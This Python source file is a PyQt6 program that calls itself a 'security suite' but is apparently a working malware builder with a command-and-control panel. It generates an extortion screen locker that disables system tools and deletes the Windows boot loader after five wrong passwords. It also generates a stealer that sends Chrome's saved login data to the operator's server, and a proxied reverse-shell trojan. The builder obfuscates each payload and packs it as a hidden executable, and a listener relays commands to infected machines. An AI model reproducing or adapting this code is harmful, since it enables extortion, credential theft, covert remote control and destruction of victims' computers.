import os
import sys
import base64
import subprocess
import socket
import threading
import zlib
import marshal
import random
import string
from PyQt6.QtWidgets import (QApplication, QMainWindow, QWidget, QVBoxLayout, QHBoxLayout,
                             QLabel, QLineEdit, QPushButton, QComboBox, QTabWidget,
                             QTextEdit, QListWidget, QMessageBox, QFrame)
from PyQt6.QtCore import Qt, pyqtSignal
from PyQt6.QtGui import QFont, QPixmap, QIcon

# --- СТИЛИ (AMERICAN DARK) ---
STYLE = """
QMainWindow, QWidget {
    background-color: #050505;
    color: #ffffff;
    font-family: 'Segoe UI', 'Helvetica Neue', sans-serif;
    font-size: 14px;
}
QTabWidget::pane {
    border: 1px solid #222222;
    border-radius: 10px;
    background-color: #0a0a0a;
}
QTabBar::tab {
    background: transparent;
    color: #555555;
    padding: 12px 24px;
    font-size: 14px;
    font-weight: 600;
    text-transform: uppercase;
}
QTabBar::tab:selected {
    color: #ffffff;
    border-bottom: 2px solid #ffffff;
}
QLineEdit, QComboBox, QTextEdit, QListWidget {
    background-color: #111111;
    border: 1px solid #333333;
    border-radius: 6px;
    padding: 10px;
    color: #ffffff;
}
QPushButton {
    background-color: #ffffff;
    border: none;
    border-radius: 6px;
    padding: 12px;
    font-weight: bold;
    color: #000000;
}
QPushButton:hover {
    background-color: #cccccc;
}
QLabel#title {
    font-size: 28px;
    font-weight: 900;
    letter-spacing: 2px;
}
"""

class NerrorAllInOne(QMainWindow):
    client_connected = pyqtSignal(str, socket.socket, str) # ip, sock, pass

    def __init__(self):
        super().__init__()
        self.setWindowTitle("ZeroLag Security Suite")
        self.resize(1000, 700)
        self.setStyleSheet(STYLE)

        self.clients = {}
        self.selected_client = None

        # Верхняя панель с глазом
        top_bar = QWidget()
        top_layout = QVBoxLayout(top_bar)
        top_layout.setAlignment(Qt.AlignmentFlag.AlignCenter)
        
        eye_label = QLabel("👁") # Черный глаз
        eye_label.setStyleSheet("font-size: 50px; color: #333;")
        top_layout.addWidget(eye_label)
        
        title = QLabel("ZEROLAG SUITE")
        title.setObjectName("title")
        title.setAlignment(Qt.AlignmentFlag.AlignCenter)
        top_layout.addWidget(title)

        tabs = QTabWidget()
        self.builder_tab = QWidget()
        self.server_tab = QWidget()

        self.init_builder_ui()
        self.init_server_ui()

        tabs.addTab(self.builder_tab, "Generator")
        tabs.addTab(self.server_tab, "C2 Panel")
        
        main_layout = QVBoxLayout()
        main_layout.addWidget(top_bar)
        main_layout.addWidget(tabs)
        
        central = QWidget()
        central.setLayout(main_layout)
        self.setCentralWidget(central)

    def init_builder_ui(self):
        layout = QVBoxLayout()
        
        self.name_entry = QLineEdit()
        self.name_entry.setPlaceholderText("File Name (e.g., update)")
        layout.addWidget(self.name_entry)

        self.os_combo = QComboBox()
        self.os_combo.addItems(["Windows", "Android"])
        layout.addWidget(self.os_combo)

        self.payload_combo = QComboBox()
        self.payload_combo.addItems(["RAT", "Stealer", "Winlocker"])
        layout.addWidget(self.payload_combo)

        self.ip_entry = QLineEdit()
        self.ip_entry.setPlaceholderText("C2 Server IP")
        layout.addWidget(self.ip_entry)

        build_btn = QPushButton("GENERATE PAYLOAD")
        build_btn.clicked.connect(self.build_payload)
        layout.addWidget(build_btn)

        self.builder_tab.setLayout(layout)

    def init_server_ui(self):
        layout = QHBoxLayout()

        left_layout = QVBoxLayout()
        left_layout.addWidget(QLabel("Connected Devices:"))
        self.client_list = QListWidget()
        self.client_list.itemClicked.connect(self.select_client)
        left_layout.addWidget(self.client_list)
        layout.addLayout(left_layout, 1)

        right_layout = QVBoxLayout()
        right_layout.addWidget(QLabel("Terminal / Info:"))
        self.console = QTextEdit()
        self.console.setReadOnly(True)
        right_layout.addWidget(self.console)

        cmd_layout = QHBoxLayout()
        self.cmd_input = QLineEdit()
        self.cmd_input.setPlaceholderText("Enter command...")
        self.cmd_input.returnPressed.connect(self.send_command)
        cmd_layout.addWidget(self.cmd_input)

        send_btn = QPushButton("Send")
        send_btn.clicked.connect(self.send_command)
        cmd_layout.addWidget(send_btn)
        right_layout.addLayout(cmd_layout)

        layout.addLayout(right_layout, 3)
        self.server_tab.setLayout(layout)

        threading.Thread(target=self.start_server, daemon=True).start()
        self.client_connected.connect(self.add_client)

    def build_payload(self):
        filename = self.name_entry.text() or "system32"
        target_os = self.os_combo.currentText()
        payload_type = self.payload_combo.currentText()
        ip = self.ip_entry.text()

        if not ip:
            QMessageBox.warning(self, "Error", "Enter C2 IP!")
            return

        os.makedirs("build_temp", exist_ok=True)
        payload_file = "build_temp/payload.py"

        if target_os == "Windows":
            if payload_type == "Winlocker":
                code = self.get_winlocker()
            elif payload_type == "Stealer":
                code = self.get_stealer(ip)
            else:
                code = self.get_rat(ip)

            # Улучшенная обфускация (Marshal + Zlib + Base64)
            compiled = marshal.dumps(compile(code, '<string>', 'exec'))
            compressed = zlib.compress(compiled)
            encoded = base64.b64encode(compressed).decode('utf-8')
            
            final_code = f"""
import base64, zlib, marshal
exec(marshal.loads(zlib.decompress(base64.b64decode('{encoded}'))))
"""
            with open(payload_file, "w", encoding="utf-8") as f:
                f.write(final_code)

            QMessageBox.information(self, "Build", "Compiling EXE, please wait...")

            try:
                cmd = f"py -m PyInstaller --onefile --noconsole --name {filename} {payload_file}"
                subprocess.run(cmd, shell=True, check=True)
                QMessageBox.information(self, "Success", f"File {filename}.exe in dist folder!")
            except Exception as e:
                QMessageBox.critical(self, "Error", f"Compile error: {e}")
        else:
            QMessageBox.information(self, "Android", "Android build not implemented yet.")

    def get_winlocker(self):
        # Генерируем случайный 5-значный пароль
        pwd = ''.join(random.choices(string.digits, k=5))
        return f"""
import ctypes, tkinter as tk, os, subprocess, sys, base64
from tkinter import messagebox

PASSWORD = "{pwd}"
ATTEMPTS = 5

# Блокируем диспетчер задач, CMD, Реестр
def block_tools():
    try:
        subprocess.run('reg add HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Policies\\\\System /v DisableTaskMgr /t REG_DWORD /d 1 /f', shell=True)
        subprocess.run('reg add HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Policies\\\\System /v DisableCMD /t REG_DWORD /d 1 /f', shell=True)
        subprocess.run('reg add HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Policies\\\\System /v DisableRegistryTools /t REG_DWORD /d 1 /f', shell=True)
    except: pass

# Снос винды
def wipe_pc():
    try:
        subprocess.run('shutdown /s /t 0', shell=True)
        subprocess.run('bcdedit /delete {{current}} /f', shell=True) # Ломаем загрузчик
    except: pass

block_tools()
ctypes.windll.user32.BlockInput(True)

root = tk.Tk()
root.attributes("-fullscreen", True)
root.configure(bg="black")
root.protocol("WM_DELETE_WINDOW", lambda: None) # Запрет закрытия

tk.Label(root, text="ВАС ЗАМЕТИЛИ", fg="white", bg="black", font=("Segoe UI", 50, "bold")).pack(pady=(100, 10))
tk.Label(root, text="для разблокировки пишите сюда - markichX3(TG)", fg="gray", bg="black", font=("Segoe UI", 14)).pack()

entry = tk.Entry(root, show="*", font=("Segoe UI", 20))
entry.pack(pady=50)

attempts_label = tk.Label(root, text="", fg="red", bg="black", font=("Segoe UI", 14))
attempts_label.pack()

def check():
    global ATTEMPTS
    if entry.get() == PASSWORD:
        root.destroy()
        ctypes.windll.user32.BlockInput(False)
    else:
        ATTEMPTS -= 1
        if ATTEMPTS <= 0:
            wipe_pc()
        else:
            attempts_label.config(text=f"РАБОТАЕТ КОМАНДА ZEROLAG\\nОСТАЛОСЬ {{ATTEMPTS}} ПОПЫТОК")

btn = tk.Button(root, text="ВОЙТИ", command=check, bg="white", fg="black")
btn.pack(pady=20)

# Отправляем пароль на сервер (в C2)
try:
    import requests
    requests.post("http://{{IP}}/log", data={{"pwd": PASSWORD, "host": os.getenv('COMPUTERNAME')}}, timeout=2)
except: pass

root.mainloop()
"""

    def get_stealer(self, ip):
        return f"""
import os, requests, base64
user = os.getenv("USERPROFILE")
login_data = os.path.join(user, "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Login Data")
if os.path.exists(login_data):
    with open(login_data, "rb") as f:
        data = base64.b64encode(f.read()).decode()
    try:
        requests.post("http://{ip}/steal", data={{'cookies': data}})
    except: pass
"""

    def get_rat(self, ip):
        # RAT с генерацией пароля для отправки на сервер
        pwd = ''.join(random.choices(string.digits, k=5))
        return f"""
import socket, subprocess, os, sys, time, socks
PROXY_IP = "176.53.141.25"
PROXY_PORT = 8000
PROXY_USER = "RH52Yn"
PROXY_PASS = "mZQrKo"
C2_IP = "{ip}"
C2_PORT = 4444
PWD = "{pwd}"

def connect():
    while True:
        try:
            s = socks.socksocket()
            s.set_proxy(socks.SOCKS5, PROXY_IP, PROXY_PORT, username=PROXY_USER, password=PROXY_PASS)
            s.connect((C2_IP, C2_PORT))
            s.send(f"PWD:{{PWD}}|HOST:{{os.getenv('COMPUTERNAME')}}".encode()) # Отправляем пароль
            while True:
                data = s.recv(1024).decode('utf-8')
                if not data: break
                if data.strip() == "uninstall":
                    bat = os.path.join(os.environ['TEMP'], "cleanup.bat")
                    with open(bat, "w") as f: f.write(f"@echo off\\nping 127.0.0.1 -n 3 > nul\\ndel /f /q {{sys.executable}}\\ndel %~f0")
                    subprocess.Popen(bat, shell=True); sys.exit()
                try:
                    out = subprocess.check_output(data, shell=True, stderr=subprocess.STDOUT, timeout=10)
                    s.send(out)
                except Exception as e:
                    s.send(str(e).encode())
        except Exception:
            time.sleep(5)

if __name__ == "__main__":
    if sys.platform == "win32":
        import ctypes
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    connect()
"""

    def start_server(self):
        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.bind(("0.0.0.0", 4444))
        server.listen(5)
        self.console.append("[*] Server listening on port 4444...")
        
        while True:
            client, addr = server.accept()
            # Читаем первый пакет (там пароль и хост)
            try:
                init_data = client.recv(1024).decode('utf-8')
                pwd = init_data.split("|")[0].replace("PWD:", "")
                host = init_data.split("|")[1].replace("HOST:", "")
                self.client_connected.emit(str(addr[0]), client, f"{{host}} (PWD: {{pwd}})")
            except:
                self.client_connected.emit(str(addr[0]), client, "Unknown")

    def add_client(self, ip, client_socket, info):
        self.clients[ip] = client_socket
        self.client_list.addItem(f"{{ip}} - {{info}}")
        self.console.append(f"[+] New connection from {{ip}} | {{info}}")

    def select_client(self, item):
        self.selected_client = item.text().split(" - ")[0]
        self.console.append(f"[*] Selected {{self.selected_client}}")

    def send_command(self):
        if not self.selected_client:
            return
        cmd = self.cmd_input.text()
        self.cmd_input.clear()
        self.console.append(f"> {{cmd}}")
        try:
            sock = self.clients[self.selected_client]
            sock.send(cmd.encode('utf-8'))
            response = sock.recv(4096).decode('utf-8', errors='ignore')
            self.console.append(response)
        except Exception as e:
            self.console.append(f"[!] Error: {{e}}")

if __name__ == "__main__":
    app = QApplication(sys.argv)
    window = NerrorAllInOne()
    window.show()
    sys.exit(app.exec())
